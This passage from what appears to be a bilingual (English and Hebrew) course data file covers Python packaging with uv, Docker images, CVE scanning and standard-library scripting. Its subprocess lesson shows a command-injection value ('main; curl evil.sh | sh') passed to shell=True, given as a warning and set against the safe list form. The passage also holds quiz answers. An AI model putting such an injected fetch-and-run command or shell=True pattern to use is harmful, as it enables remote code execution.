      h: { en: "The same set in Docker, and a daily look for CVEs", he: "אותו סט ב-Docker, וחיפוש יומי של CVEs" },
      body: {
        en: `<p>This Dockerfile has two stages. In the first, notice that the dependencies are installed <em>before</em> the code is copied. In the second, notice what is missing:</p>
<pre># syntax=docker/dockerfile:1
FROM python:3.13-slim AS build
COPY --from=ghcr.io/astral-sh/uv:0.14 /uv /uvx /bin/     # pin the uv version you tested
ENV UV_COMPILE_BYTECODE=1 UV_LINK_MODE=copy UV_PYTHON_DOWNLOADS=never
WORKDIR /app
# 1) dependencies only: this layer is cached until uv.lock changes
RUN --mount=type=cache,target=/root/.cache/uv \\
    --mount=type=bind,source=uv.lock,target=uv.lock \\
    --mount=type=bind,source=pyproject.toml,target=pyproject.toml \\
    uv sync --frozen --no-dev --no-install-project
# 2) then the code (changes often, cheap layer)
COPY . .
RUN --mount=type=cache,target=/root/.cache/uv uv sync --frozen --no-dev

FROM python:3.13-slim
RUN useradd --uid 10001 --create-home app
COPY --from=build --chown=app:app /app /app
ENV PATH="/app/.venv/bin:$PATH" PYTHONUNBUFFERED=1
USER 10001
WORKDIR /app
CMD ["python", "-m", "deployer"]          # exec form: Python gets SIGTERM directly</pre>
<p>A code change now rebuilds only the cheap layer, because the dependency layer depends on <code>uv.lock</code> alone. The final image contains the ready venv, and neither uv nor its cache. The process runs as a regular user, and the exec form of <code>CMD</code> lets Python receive SIGTERM directly.</p>
<p>Both stages start from <code>slim</code>. The table shows why that's the usual choice, and what the smaller images cost you:</p>
<table>
<tr><th>Base</th><th>Approx. size</th><th>Good</th><th>Watch out</th></tr>
<tr><td><code>python:3.13</code></td><td>~1 GB</td><td>Compilers included</td><td>Huge attack surface; use only as a build stage</td></tr>
<tr><td><code>python:3.13-slim</code></td><td>~120-150 MB</td><td>glibc, manylinux wheels just work. The default choice.</td><td>No compilers (that's the point)</td></tr>
<tr><td><code>python:3.13-alpine</code></td><td>~50 MB</td><td>Small for pure-Python apps</td><td>musl: missing wheels compile from source; slower builds</td></tr>
<tr><td>distroless (<code>gcr.io/distroless/python3-debian13</code>)</td><td>~50-60 MB</td><td>No shell, no package manager</td><td>Python is Debian's (3.13 on trixie), at <code>/usr/bin/python</code>: your venv must be built for the same version and path</td></tr>
</table>
<p>A lock has one weakness: it also keeps old versions with known holes. New advisories are published for versions you locked months ago, so <strong>scan the dependencies for CVEs</strong> on every PR and every night:</p>
<pre>$ uv export --frozen --no-dev --no-emit-project --format requirements-txt &gt; /tmp/req.txt
$ uvx pip-audit -r /tmp/req.txt --strict
Found 8 known vulnerabilities in 1 package
Name   Version ID              Fix Versions
------ ------- --------------- ------------
jinja2 3.1.3   PYSEC-2026-1474 3.1.4
jinja2 3.1.3   PYSEC-2026-1475 3.1.5
jinja2 3.1.3   PYSEC-2026-1471 3.1.6
...</pre>
<p><code>--no-emit-project</code> leaves your own package out of the list, because pip-audit can't check it by hash. In the output, take the highest version in the last column: only 3.1.6 fixes everything shown here. pip-audit uses the advisory data of PyPI and OSV. For the packages of the operating system add an image scanner (Trivy, Grype), and keep an SBOM, a list of everything in the image.</p>
<p>So what do you do on that Tuesday? Roll back to the previous image <em>by its digest</em>, because that image still contains the old Werkzeug. A rebuild doesn't. Then commit a lock, install with <code>--frozen</code>, and promote one image from staging to production. The sentence to remember is: ranges in pyproject, exact versions in the lock. More on trusting what you install is in <a href="#/lesson/staff-supply-chain">software supply chain</a>, and the running service itself is the subject of <a href="#/lesson/py-production-services">Python services in production</a>.</p>`,
        he: `<p>ב-Dockerfile הזה יש שני שלבים. בראשון, שים לב שהתלויות מותקנות <em>לפני</em> שהקוד מועתק. בשני, שים לב מה חסר:</p>
<pre># syntax=docker/dockerfile:1
FROM python:3.13-slim AS build
COPY --from=ghcr.io/astral-sh/uv:0.14 /uv /uvx /bin/     # pin the uv version you tested
ENV UV_COMPILE_BYTECODE=1 UV_LINK_MODE=copy UV_PYTHON_DOWNLOADS=never
WORKDIR /app
# 1) dependencies only: this layer is cached until uv.lock changes
RUN --mount=type=cache,target=/root/.cache/uv \\
    --mount=type=bind,source=uv.lock,target=uv.lock \\
    --mount=type=bind,source=pyproject.toml,target=pyproject.toml \\
    uv sync --frozen --no-dev --no-install-project
# 2) then the code (changes often, cheap layer)
COPY . .
RUN --mount=type=cache,target=/root/.cache/uv uv sync --frozen --no-dev

FROM python:3.13-slim
RUN useradd --uid 10001 --create-home app
COPY --from=build --chown=app:app /app /app
ENV PATH="/app/.venv/bin:$PATH" PYTHONUNBUFFERED=1
USER 10001
WORKDIR /app
CMD ["python", "-m", "deployer"]          # exec form: Python gets SIGTERM directly</pre>
<p>שינוי בקוד בונה עכשיו מחדש רק את השכבה הזולה, כי שכבת התלויות תלויה רק ב-<code>uv.lock</code>. ב-image הסופי נמצא ה-venv המוכן, בלי uv ובלי ה-cache שלו. ה-process רץ בתור משתמש רגיל, וצורת ה-exec של <code>CMD</code> מאפשרת ל-Python לקבל את SIGTERM ישירות.</p>
<p>שני השלבים מתחילים מ-<code>slim</code>. הטבלה מראה למה זו הבחירה הרגילה, ומה המחיר של images קטנים יותר:</p>
<table>
<tr><th>בסיס</th><th>גודל משוער</th><th>יתרון</th><th>שים לב</th></tr>
<tr><td><code>python:3.13</code></td><td>~1 GB</td><td>כולל קומפיילרים</td><td>שטח תקיפה ענק; רק כשלב build</td></tr>
<tr><td><code>python:3.13-slim</code></td><td>~120-150 MB</td><td>glibc, wheels של manylinux פשוט עובדים. בחירת ברירת המחדל.</td><td>אין קומפיילרים (וזו בדיוק הכוונה)</td></tr>
<tr><td><code>python:3.13-alpine</code></td><td>~50 MB</td><td>קטן לאפליקציות של Python טהור</td><td>musl: wheels חסרים מתקמפלים מהמקור; builds איטיים יותר</td></tr>
<tr><td>distroless (<code>gcr.io/distroless/python3-debian13</code>)</td><td>~50-60 MB</td><td>אין shell, אין package manager</td><td>ה-Python הוא של Debian (גרסה 3.13 ב-trixie) ונמצא ב-<code>/usr/bin/python</code>: ה-venv חייב להיבנות לאותה גרסה ולאותו נתיב</td></tr>
</table>
<p>ל-lock יש חולשה אחת: הוא שומר גם גרסאות ישנות עם חורים ידועים. advisories חדשים מתפרסמים על גרסאות שנעלת לפני חודשים, ולכן <strong>סורקים את התלויות ל-CVEs</strong> בכל PR ובכל לילה:</p>
<pre>$ uv export --frozen --no-dev --no-emit-project --format requirements-txt &gt; /tmp/req.txt
$ uvx pip-audit -r /tmp/req.txt --strict
Found 8 known vulnerabilities in 1 package
Name   Version ID              Fix Versions
------ ------- --------------- ------------
jinja2 3.1.3   PYSEC-2026-1474 3.1.4
jinja2 3.1.3   PYSEC-2026-1475 3.1.5
jinja2 3.1.3   PYSEC-2026-1471 3.1.6
...</pre>
<p>הדגל <code>--no-emit-project</code> משאיר את החבילה שלך מחוץ לרשימה, כי pip-audit לא יכול לבדוק אותה לפי hash. בפלט, קח את הגרסה הגבוהה ביותר בעמודה האחרונה: רק 3.1.6 מתקנת את כל מה שמופיע כאן. הכלי pip-audit משתמש במידע של PyPI ו-OSV. לחבילות של מערכת ההפעלה הוסף סורק images (Trivy או Grype), ושמור SBOM, רשימה של כל מה שיש ב-image.</p>
<p>אז מה עושים באותו יום שלישי? חוזרים ל-image הקודם <em>לפי ה-digest שלו</em>, כי בתוכו עדיין נמצא ה-Werkzeug הישן. ב-build חדש הוא לא נמצא. אחר כך עושים commit ל-lock, מתקינים עם <code>--frozen</code>, ומקדמים image אחד מ-staging ל-production. המשפט לזכור: טווחים ב-pyproject, גרסאות מדויקות ב-lock. עוד על אמון במה שמתקינים יש בשיעור על <a href="#/lesson/staff-supply-chain">software supply chain</a>, והשירות עצמו כשהוא רץ הוא הנושא של <a href="#/lesson/py-production-services">שירותי Python בפרודקשן</a>.</p>`
      }
    }
  ],
  diagram: "pyproject.toml (intent: ranges)\n      │  uv lock  (resolve ONCE)\n      ▼\nuv.lock (reality: exact versions + sha256 of every wheel)   <- committed\n      │  uv sync --locked / --frozen   (no resolution)\n      ├──▶ laptop .venv\n      ├──▶ CI .venv   ──▶ tests, mypy, pip-audit\n      └──▶ Docker build stage (slim, glibc wheels) ──▶ image digest sha256:ab12..\n                                                        │ promote the SAME digest\n                                                        ▼\n                                               staging  ──▶  prod",
  handsOn: [
    { cmd: `python -c "import sys; print(sys.executable, sys.prefix != sys.base_prefix)"; python -m pip --version`, what: { en: "Which interpreter am I running, am I in a venv, and which pip belongs to it?", he: "איזה interpreter רץ, האם אני בתוך venv, ואיזה pip שייך לו?" } },
    { cmd: `python -m venv /tmp/v && cat /tmp/v/pyvenv.cfg && ls -l /tmp/v/bin/python`, what: { en: "See that a venv is just a config file, a symlink and an empty site-packages.", he: "תראה ש-venv הוא רק קובץ config, symlink ו-site-packages ריק." } },
    { cmd: `uv init demo && cd demo && uv add httpx && uv tree && head -30 uv.lock`, what: { en: "Create a project, add a dependency, and read the lock: exact versions and hashes for the whole tree.", he: "צור פרויקט, הוסף תלות, וקרא את ה-lock: גרסאות מדויקות ו-hashes לכל העץ." } },
    { cmd: `python -m pip download numpy --no-deps --only-binary=:all: --platform musllinux_1_2_x86_64 --python-version 3.13 -d /tmp/w && ls /tmp/w`, what: { en: "Check whether a package ships a musllinux wheel for your Python before you choose Alpine.", he: "בדוק אם חבילה מפרסמת wheel של musllinux לגרסת ה-Python שלך לפני שאתה בוחר ב-Alpine." } },
    { cmd: `uv export --frozen --no-emit-project --format requirements-txt > /tmp/req.txt && uvx pip-audit -r /tmp/req.txt`, what: { en: "Scan the locked dependency set for known vulnerabilities.", he: "סרוק את סט התלויות הנעול לחולשות ידועות." } }
  ],
  mnemonic: {
    en: "Range in pyproject, pin in the lock, sync frozen, build slim, promote the digest, audit nightly.",
    he: "טווח ב-pyproject, נעילה ב-lock, sync frozen, build על slim, מקדמים את ה-digest, audit כל לילה."
  },
  pitfalls: [
    { en: "Pinning only direct dependencies in requirements.txt. Transitive ones float, and a rebuild weeks later pulls a new major version: ImportError in prod while laptops with old venvs work fine.", he: "לנעול רק תלויות ישירות ב-requirements.txt. התלויות הטרנזיטיביות צפות, ו-build מחדש אחרי כמה שבועות מושך גרסת major חדשה: ImportError בפרודקשן, בזמן שלפטופים עם venvs ישנים עובדים מצוין." },
    { en: "Rolling back by rebuilding the old commit. Without a lock, the old commit resolves today's versions and breaks the same way; roll back to the previous image digest instead.", he: "rollback על ידי build מחדש של ה-commit הישן. בלי lock, ה-commit הישן פותר את הגרסאות של היום ונשבר באותה דרך; עשה rollback ל-digest של ה-image הקודם." },
    { en: "Choosing Alpine to save 70 MB, then compiling numpy/cryptography/grpcio from source for 20 minutes per build, with a different libc in prod than in your tests.", he: "לבחור ב-Alpine כדי לחסוך 70 MB, ואז לקמפל numpy, cryptography ו-grpcio מהמקור 20 דקות בכל build, עם libc שונה בפרודקשן ממה שבבדיקות." },
    { en: "Using --extra-index-url for internal packages: public PyPI can serve a higher-versioned package with the same name (dependency confusion).", he: "שימוש ב---extra-index-url לחבילות פנימיות: PyPI הציבורי יכול להגיש חבילה עם אותו שם וגרסה גבוהה יותר (dependency confusion)." }
  ],
  interview: [
    {
      q: { en: "A service works on every laptop but fails in the freshly built container with ImportError. Walk through your diagnosis and the long-term fix.", he: "שירות עובד על כל לפטופ אבל נכשל ב-container שנבנה עכשיו עם ImportError. תאר את האבחון ואת הפתרון לטווח הארוך." },
      a: { en: "First mitigate: roll back to the previous image digest (not a rebuild). Then diff environments: run pip freeze (or uv pip list) in the old image, the new image and a laptop; the culprit is usually a transitive package that jumped a major version, e.g. Werkzeug 3 under Flask 2.2. Also check interpreter version and platform (python:3.12 vs 3.13 base tags, Alpine vs Debian). Short term: add a constraint (Werkzeug<3) or upgrade the parent. Long term: commit a full lockfile with hashes (uv.lock or pip-compile --generate-hashes), install with uv sync --frozen in Docker and --locked in CI, pin the base image by digest, build once and promote the same image digest through environments, and move upgrades into Renovate/Dependabot PRs that run tests.", he: "קודם מקטינים נזק: rollback ל-digest של ה-image הקודם (לא build מחדש). אחר כך משווים סביבות: מריצים pip freeze (או uv pip list) ב-image הישן, ב-image החדש ובלפטופ; האשם הוא בדרך כלל חבילה טרנזיטיבית שקפצה גרסת major, למשל Werkzeug 3 מתחת ל-Flask 2.2. בודקים גם את גרסת ה-interpreter והפלטפורמה (python:3.12 מול 3.13 ב-tag של הבסיס, Alpine מול Debian). לטווח קצר: מוסיפים constraint (Werkzeug<3) או משדרגים את החבילה האב. לטווח ארוך: commit ל-lockfile מלא עם hashes (uv.lock או pip-compile --generate-hashes), התקנה עם uv sync --frozen ב-Docker ועם הדגל --locked ב-CI, נעילת ה-image הבסיסי לפי digest, build פעם אחת וקידום של אותו digest בין הסביבות, והעברת שדרוגים ל-PRs של Renovate/Dependabot שמריצים בדיקות." }
    },
    {
      q: { en: "Why do Python images based on Alpine often build slower and end up bigger than slim images?", he: "למה images של Python על בסיס Alpine נבנים לעתים קרובות לאט יותר ויוצאים גדולים יותר מ-images של slim?" },
      a: { en: "Most compiled packages publish manylinux wheels built against glibc. Alpine uses musl, so pip needs musllinux wheels; when a package or version lacks one, pip falls back to the sdist and compiles it, which requires installing gcc, headers and libraries (often left in the image), takes minutes per package, and produces binaries built differently from what upstream tested. Coverage of musllinux wheels has improved a lot, but slim (Debian, glibc) remains the safe default; use multi-stage builds and distroless if size matters.", he: "רוב החבילות המקומפלות מפרסמות wheels של manylinux שנבנו מול glibc. Alpine משתמש ב-musl, אז pip צריך wheels של musllinux; כשלחבילה או לגרסה אין כזה, pip נופל ל-sdist ומקמפל אותו, וזה דורש להתקין gcc, headers וספריות (שלעתים קרובות נשארים ב-image), לוקח דקות לכל חבילה, ומייצר בינאריים שנבנו אחרת ממה שה-upstream בדק. הכיסוי של wheels ל-musllinux השתפר מאוד, אבל slim (Debian, glibc) נשאר ברירת המחדל הבטוחה; אם הגודל חשוב, משתמשים ב-multi-stage builds וב-distroless." }
    }
  ],
  quiz: [
    {
      q: { en: "What is the difference between uv sync --locked and uv sync --frozen?", he: "מה ההבדל בין uv sync --locked לבין uv sync --frozen?" },
      options: [ { en: "No difference", he: "אין הבדל" }, { en: "--locked errors if uv.lock is stale vs pyproject; --frozen uses uv.lock as-is without checking", he: "--locked נכשל אם uv.lock לא מעודכן ביחס ל-pyproject; --frozen משתמש ב-uv.lock כמו שהוא בלי לבדוק" }, { en: "--frozen upgrades all packages", he: "--frozen משדרג את כל החבילות" }, { en: "--locked skips dev dependencies", he: "--locked מדלג על תלויות dev" } ],
      answer: 1,
      explain: { en: "Both avoid re-resolution. --locked is the CI guard against a forgotten lock update; --frozen is for builds where only the lock is present.", he: "שניהם נמנעים מפתרון מחדש. --locked הוא השומר ב-CI מפני עדכון lock שנשכח; --frozen מיועד ל-builds שבהם יש רק את ה-lock." }
    },
    {
      q: { en: "A wheel is named cryptography-43.0.1-cp39-abi3-manylinux_2_28_x86_64.whl. Where will pip refuse it?", he: "ל-wheel קוראים cryptography-43.0.1-cp39-abi3-manylinux_2_28_x86_64.whl. איפה pip יסרב להתקין אותו?" },
      options: [ { en: "Debian 12 with Python 3.12", he: "Debian 12 עם Python 3.12" }, { en: "Alpine 3.20 (musl)", he: "Alpine 3.20 (musl)" }, { en: "Ubuntu 24.04 with Python 3.13", he: "Ubuntu 24.04 עם Python 3.13" }, { en: "Amazon Linux 2023 x86_64", he: "Amazon Linux 2023 x86_64" } ],
      answer: 1,
      explain: { en: "manylinux wheels need glibc (here >= 2.28). Alpine uses musl and needs a musllinux wheel, or it compiles from the sdist. abi3 means the stable ABI: it works on CPython 3.9 and newer.", he: "wheels של manylinux צריכים glibc (כאן 2.28 ומעלה). Alpine משתמש ב-musl וצריך wheel של musllinux, אחרת הוא מקמפל מה-sdist. abi3 פירושו ה-ABI היציב: עובד על CPython 3.9 ומעלה." }
    },
    {
      q: { en: "Prod broke after a rebuild because a transitive dependency released a new major. What is the fastest safe mitigation?", he: "פרודקשן נשבר אחרי build מחדש כי תלות טרנזיטיבית שחררה major חדש. מה המיטיגציה המהירה והבטוחה ביותר?" },
      options: [ { en: "Rebuild the previous git commit and deploy it", he: "לבנות מחדש את ה-commit הקודם ולפרוס אותו" }, { en: "Redeploy the previous image by digest", he: "לפרוס מחדש את ה-image הקודם לפי digest" }, { en: "pip install the old version inside the running pods", he: "להריץ pip install לגרסה הישנה בתוך ה-Pods שרצים" }, { en: "Restart the pods", he: "לעשות restart ל-Pods" } ],
      answer: 1,
      explain: { en: "The old image contains the old, working dependency set. Rebuilding the old commit re-resolves today's versions and fails the same way; patching live pods is lost on the next restart.", he: "ה-image הישן מכיל את סט התלויות הישן שעובד. build מחדש של ה-commit הישן פותר את הגרסאות של היום ונכשל באותה דרך; תיקון של Pods חיים נעלם ב-restart הבא." }
    }
  ],
  related: ["staff-supply-chain", "py-typing-validation", "py-stdlib-for-infra", "py-production-services", "python-infra-toolbox", "python-web-frameworks"]
});

INFRA.glossary.push({ term: "venv", track: "python", def: { en: "A Python virtual environment: a directory with its own site-packages and a link to a base interpreter, isolating a project's dependencies.", he: "סביבה וירטואלית של Python: תיקייה עם site-packages משלה וקישור ל-interpreter בסיסי, שמבודדת את התלויות של פרויקט." }, lesson: "py-packaging-envs", aliases: ["virtualenv", "virtual environment", ".venv"] });
INFRA.glossary.push({ term: "Wheel", track: "python", def: { en: "A pre-built Python package (.whl zip) whose filename tags (cp312, manylinux_2_17_x86_64) declare which interpreters and platforms it runs on; installs without compiling.", he: "חבילת Python בנויה מראש (קובץ zip עם סיומת .whl) שתגיות השם שלה (cp312, manylinux_2_17_x86_64) מצהירות על אילו interpreters ופלטפורמות היא רצה; מותקנת בלי קומפילציה." }, lesson: "py-packaging-envs", aliases: ["wheels", "sdist", ".whl"] });
INFRA.glossary.push({ term: "manylinux", track: "python", def: { en: "The wheel platform tag for glibc-based Linux (PEP 600); Alpine's musl needs musllinux wheels instead (PEP 656).", he: "תגית הפלטפורמה של wheels ל-Linux מבוסס glibc (PEP 600); musl של Alpine צריך במקום זה wheels של musllinux (PEP 656)." }, lesson: "py-packaging-envs", aliases: ["musllinux"] });
INFRA.glossary.push({ term: "uv", track: "python", def: { en: "Astral's Rust-based Python package and project manager: resolver, installer, venv and Python version manager, with a universal uv.lock lockfile.", he: "מנהל החבילות והפרויקטים של Astral ל-Python, כתוב ב-Rust: resolver, installer, ניהול venv וגרסאות Python, עם lockfile אוניברסלי בשם uv.lock." }, lesson: "py-packaging-envs", aliases: ["uv.lock", "uvx"] });
INFRA.glossary.push({ term: "pyproject.toml", track: "python", def: { en: "The standard Python project file: [project] metadata and dependencies (PEP 621), build backend (PEP 517/518) and tool settings.", he: "קובץ הפרויקט הסטנדרטי של Python: metadata ותלויות תחת [project] (PEP 621), build backend (PEP 517/518) והגדרות של כלים." }, lesson: "py-packaging-envs" });

INFRA.lessons.push({
  id: "py-stdlib-for-infra",
  track: "python",
  order: 5,
  icon: "🧰",
  level: 2,
  minutes: 18,
  title: { en: "The Standard Library You Actually Use in Infra Work", he: "הספרייה הסטנדרטית שבאמת משתמשים בה בעבודת תשתיות" },
  tldr: {
    en: "Before you pip install anything for a script: pathlib for files, subprocess.run with a list, check=True and a timeout, argparse for CLIs, logging (never print) configured once at the entry point, tomllib/json for config, tz-aware UTC datetimes, concurrent.futures for parallel SSH/HTTP calls, and a SIGTERM handler so Kubernetes can stop you gracefully.",
    he: "לפני שאתה מתקין משהו עם pip בשביל סקריפט: pathlib לקבצים, subprocess.run עם list, check=True ו-timeout, argparse ל-CLIs, logging (אף פעם לא print) שמוגדר פעם אחת בנקודת הכניסה, tomllib/json ל-config, תאריכים ב-UTC עם timezone, concurrent.futures לקריאות SSH ו-HTTP במקביל, ו-handler ל-SIGTERM כדי ש-Kubernetes יוכל לעצור אותך בצורה מסודרת."
  },
  intro: {
    en: `<p>You inherit a script that runs every ten minutes on the bastion and checks nginx on 200 hosts. This morning there are 40 copies of it running. One host died in the night, the SSH command to it never returned, and cron kept starting new copies on top. The script prints a line per host with <code>print</code>, so nobody can say when it started. You'd like to rewrite it, but the bastion has no internet access, so there is no <code>pip install</code>.</p>
<p>You don't need one. Everything the script lacks is in the standard library that comes with Python. In this lesson we'll take the pieces one by one: files, commands with a timeout, options and logs, 200 hosts in parallel, and a clean stop. At the end you'll be able to write a script you can leave running alone.</p>`,
    he: `<p>קיבלת בירושה סקריפט שרץ כל עשר דקות על ה-bastion ובודק את nginx ב-200 שרתים. הבוקר רצים ממנו 40 עותקים. שרת אחד מת בלילה, פקודת ה-SSH אליו לא חזרה אף פעם, ו-cron המשיך להפעיל עותקים חדשים מעליה. הסקריפט מדפיס שורה לכל שרת עם <code>print</code>, ולכן אף אחד לא יודע להגיד מתי זה התחיל. היית רוצה לכתוב אותו מחדש, אבל ל-bastion אין גישה לאינטרנט, כלומר אין <code>pip install</code>.</p>
<p>לא צריך אותו. כל מה שחסר לסקריפט נמצא בספרייה הסטנדרטית שמגיעה עם Python. בשיעור הזה ניקח את החלקים אחד אחד: קבצים, פקודות עם timeout, אפשרויות ולוגים, 200 שרתים במקביל, ועצירה נקייה. בסוף תדע לכתוב סקריפט שאפשר להשאיר לבד.</p>`
  },
  analogy: {
    en: "The standard library is the toolbox that comes bolted into every truck in the fleet. It is not the fanciest set, but it is on every machine, every bastion host and every container, with no network access needed. Senior engineers know which drawer holds what, so the 2 a.m. fix script runs on the first try instead of failing on 'ModuleNotFoundError: No module named requests'.",
    he: "הספרייה הסטנדרטית היא ארגז הכלים שמוברג לכל משאית בצי. זה לא הסט הכי מפואר, אבל הוא נמצא בכל מכונה, בכל bastion ובכל container, בלי צורך ברשת. מהנדסים בכירים יודעים מה יש בכל מגירה, ולכן סקריפט התיקון של 2 בלילה רץ בניסיון הראשון ולא נופל על 'ModuleNotFoundError: No module named requests'."
  },
  sections: [
    {
      h: { en: "Files, without cutting strings", he: "קבצים, בלי לחתוך מחרוזות" },
      body: {
        en: `<p>Most infra scripts begin with paths. <code>pathlib</code> treats a path as an object, so you don't glue strings with slashes. <code>shutil</code> does the jobs you would otherwise give to <code>cp</code>, <code>df</code>, <code>which</code> and <code>tar</code>. Skim the sample and match each line with the shell command it replaces:</p>
<pre>from pathlib import Path
import shutil, tempfile, os, sys, time

base = Path("/var/lib/myapp")
cfg = base / "conf" / "app.toml"           # / joins paths, works on Windows too
cfg.parent.mkdir(parents=True, exist_ok=True)
text = cfg.read_text(encoding="utf-8") if cfg.exists() else ""

old_logs = [p for p in Path("/var/log/myapp").glob("*.log.*")
            if p.stat().st_mtime &lt; time.time() - 7 * 86400]
for p in old_logs:
    p.unlink(missing_ok=True)

usage = shutil.disk_usage("/")               # total, used, free in bytes
if usage.free / usage.total &lt; 0.10:
    log.warning("disk %.0f%% free", 100 * usage.free / usage.total)
kubectl = shutil.which("kubectl") or sys.exit("kubectl not on PATH")
shutil.copytree("templates", out_dir, dirs_exist_ok=True)
shutil.make_archive("/tmp/backup-2026-11-22", "gztar", root_dir=base)

with tempfile.TemporaryDirectory(prefix="render-") as tmp:   # removed on exit, even on error
    work = Path(tmp) / "manifest.yaml"
    work.write_text(rendered)</pre>
<p>The last block is worth copying into every script: <code>TemporaryDirectory</code> deletes itself on exit, even if the code inside fails.</p>
<p>Three habits prevent most file bugs:</p>
<ul>
<li><strong>Write config files atomically.</strong> Write a temporary file in the <em>same directory</em>, call <code>fsync</code>, and then <code>os.replace(tmp, target)</code>, which is an atomic rename on POSIX. Readers never see half a file.</li>
<li><strong>Always pass <code>encoding="utf-8"</code>.</strong> Up to Python 3.14 the default depends on the locale, and on many Windows machines it's cp1252. From 3.15 the default is UTF-8 everywhere, but your script will meet older versions.</li>
<li><strong>Watch out for huge directories.</strong> <code>Path.glob("**/*.py")</code> and <code>rglob</code> walk recursively. With millions of files prefer <code>os.scandir</code>, which returns entries without a <code>stat</code> per file.</li>
</ul>
<p>Some jobs have no Python function, though, such as <code>kubectl</code> or <code>systemctl</code>. For those you run a command, and that's where our script got stuck.</p>`,
        he: `<p>רוב הסקריפטים של תשתיות מתחילים בנתיבים. <code>pathlib</code> מתייחס לנתיב בתור אובייקט, ולכן לא מדביקים מחרוזות עם לוכסנים. <code>shutil</code> עושה את העבודות שהיית נותן ל-<code>cp</code>, ל-<code>df</code>, ל-<code>which</code> ול-<code>tar</code>. עבור על הדוגמה והתאם לכל שורה את פקודת ה-shell שהיא מחליפה:</p>
<pre>from pathlib import Path
import shutil, tempfile, os, sys, time

base = Path("/var/lib/myapp")
cfg = base / "conf" / "app.toml"           # / joins paths, works on Windows too
cfg.parent.mkdir(parents=True, exist_ok=True)
text = cfg.read_text(encoding="utf-8") if cfg.exists() else ""

old_logs = [p for p in Path("/var/log/myapp").glob("*.log.*")
            if p.stat().st_mtime &lt; time.time() - 7 * 86400]
for p in old_logs:
    p.unlink(missing_ok=True)

usage = shutil.disk_usage("/")               # total, used, free in bytes
if usage.free / usage.total &lt; 0.10:
    log.warning("disk %.0f%% free", 100 * usage.free / usage.total)
kubectl = shutil.which("kubectl") or sys.exit("kubectl not on PATH")
shutil.copytree("templates", out_dir, dirs_exist_ok=True)
shutil.make_archive("/tmp/backup-2026-11-22", "gztar", root_dir=base)

with tempfile.TemporaryDirectory(prefix="render-") as tmp:   # removed on exit, even on error
    work = Path(tmp) / "manifest.yaml"
    work.write_text(rendered)</pre>
<p>את הבלוק האחרון שווה להעתיק לכל סקריפט: <code>TemporaryDirectory</code> מוחק את עצמו ביציאה, גם אם הקוד שבתוכו נכשל.</p>
<p>שלושה הרגלים מונעים את רוב הבאגים עם קבצים:</p>
<ul>
<li><strong>כתוב קבצי config בצורה אטומית.</strong> כתוב קובץ זמני ב-<em>אותה תיקייה</em>, קרא ל-<code>fsync</code>, ואז ל-<code>os.replace(tmp, target)</code>, שהוא rename אטומי ב-POSIX. מי שקורא את הקובץ אף פעם לא רואה חצי ממנו.</li>
<li><strong>העבר תמיד <code>encoding="utf-8"</code>.</strong> עד Python 3.14 ברירת המחדל תלויה ב-locale, ובהרבה מכונות Windows היא cp1252. מגרסה 3.15 ברירת המחדל היא UTF-8 בכל מקום, אבל הסקריפט שלך יפגוש גם גרסאות ישנות.</li>
<li><strong>היזהר בתיקיות ענק.</strong> <code>Path.glob("**/*.py")</code> ו-<code>rglob</code> עוברים רקורסיבית. עם מיליוני קבצים עדיף <code>os.scandir</code>, שמחזיר רשומות בלי <code>stat</code> לכל קובץ.</li>
</ul>
<p>אבל יש עבודות שאין להן פונקציה ב-Python, כמו <code>kubectl</code> או <code>systemctl</code>. בשבילן מריצים פקודה, ושם הסקריפט שלנו נתקע.</p>`
      }
    },
    {
      h: { en: "Running commands that can't hang or be hijacked", he: "להריץ פקודות שלא נתקעות ושאי אפשר לחטוף" },
      body: {
        en: `<p>The function is <code>subprocess.run</code>, and its defaults aren't safe enough. It doesn't fail when the command fails, and it waits forever. The comments in the first call explain each argument that fixes this:</p>
<pre>import subprocess, json

res = subprocess.run(
    ["kubectl", "get", "pods", "-n", ns, "-o", "json"],   # a LIST: no shell, no quoting bugs
    check=True,              # non-zero exit -&gt; CalledProcessError (don't ignore failures)
    capture_output=True,     # stdout/stderr captured instead of inherited
    text=True,               # str instead of bytes (decoded as UTF-8 in UTF-8 locales)
    timeout=30,              # child is killed and TimeoutExpired raised after 30 s
    env={**os.environ, "KUBECONFIG": kubeconfig},
)
pods = json.loads(res.stdout)

try:
    subprocess.run(["systemctl", "restart", unit], check=True, capture_output=True, text=True, timeout=60)
except subprocess.CalledProcessError as e:
    log.error("restart %s failed rc=%d stderr=%s", unit, e.returncode, e.stderr.strip())
    raise
except subprocess.TimeoutExpired:
    log.error("restart %s hung for 60s", unit)
    raise</pre>
<p>If the exit code isn't zero you get <code>CalledProcessError</code>, with the error text of the command in <code>e.stderr</code>. If the command hangs, the child is killed after 30 seconds and you get <code>TimeoutExpired</code>. With one <code>timeout</code> argument, our bastion would have logged a dead host and moved on.</p>
<p>The command is a <em>list</em>, and that's a security decision. <strong>Never use <code>shell=True</code> with anything that came from a user, a ticket, an API or a filename.</strong> Here is the same command written both ways:</p>
<pre>branch = request.args["branch"]                 # "main; curl evil.sh | sh"
subprocess.run(f"git checkout {branch}", shell=True)        # remote code execution
subprocess.run(["git", "switch", "--", branch], check=True)    # safe: one argv element</pre>
<p>In the first form a shell reads the text, sees <code>;</code> and runs a second command. In the second form there is no shell, so the whole value is one strange branch name and git just reports an error. The <code>--</code> also stops a value like <code>-f</code> from being read as an option.</p>
<p>Some details for later:</p>
<ul>
<li>If you really need a shell (pipes, globs), wrap each value with <code>shlex.quote()</code>. Better still, do the pipe in Python.</li>
<li>Replace <code>os.system</code> and <code>os.popen</code>. They have no timeout and no error handling, and they always use a shell.</li>
<li><code>capture_output=True</code> keeps all the output in RAM. For huge output use <code>subprocess.Popen(..., stdout=PIPE)</code> and read <code>proc.stdout</code> line by line.</li>
</ul>
<p>The script can now fail properly. When it does, someone has to find out what happened and when.</p>`,
        he: `<p>הפונקציה היא <code>subprocess.run</code>, וברירות המחדל שלה לא מספיק בטוחות. היא לא נכשלת כשהפקודה נכשלת, והיא מחכה לנצח. ההערות בקריאה הראשונה מסבירות כל ארגומנט שמתקן את זה:</p>
<pre>import subprocess, json

res = subprocess.run(
    ["kubectl", "get", "pods", "-n", ns, "-o", "json"],   # a LIST: no shell, no quoting bugs
    check=True,              # non-zero exit -&gt; CalledProcessError (don't ignore failures)
    capture_output=True,     # stdout/stderr captured instead of inherited
    text=True,               # str instead of bytes (decoded as UTF-8 in UTF-8 locales)
    timeout=30,              # child is killed and TimeoutExpired raised after 30 s
    env={**os.environ, "KUBECONFIG": kubeconfig},
)
pods = json.loads(res.stdout)

try:
    subprocess.run(["systemctl", "restart", unit], check=True, capture_output=True, text=True, timeout=60)
